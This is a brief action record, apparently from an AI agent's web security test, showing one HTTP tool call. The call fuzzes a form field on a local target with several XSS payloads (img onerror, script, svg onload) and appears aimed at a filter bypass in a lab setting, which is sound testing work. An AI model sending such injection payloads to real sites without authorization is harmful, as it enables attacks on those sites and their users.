# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"form":{"name":"{{params(payload)}}"},"fuzztag":true,"keyword":"Failed","max-requests":4,"method":"POST","url":"http://127.0.0.1:32816/page","variables":{"payload":["\u003cimg src=x onerror=alert('XSS')\u003e","\u003cscript\u003ealert('XSS')\u003c/script\u003e","\u003csvg onload=alert('XSS')\u003e","test"]}},"identifier":"post_bypass_test"}
```

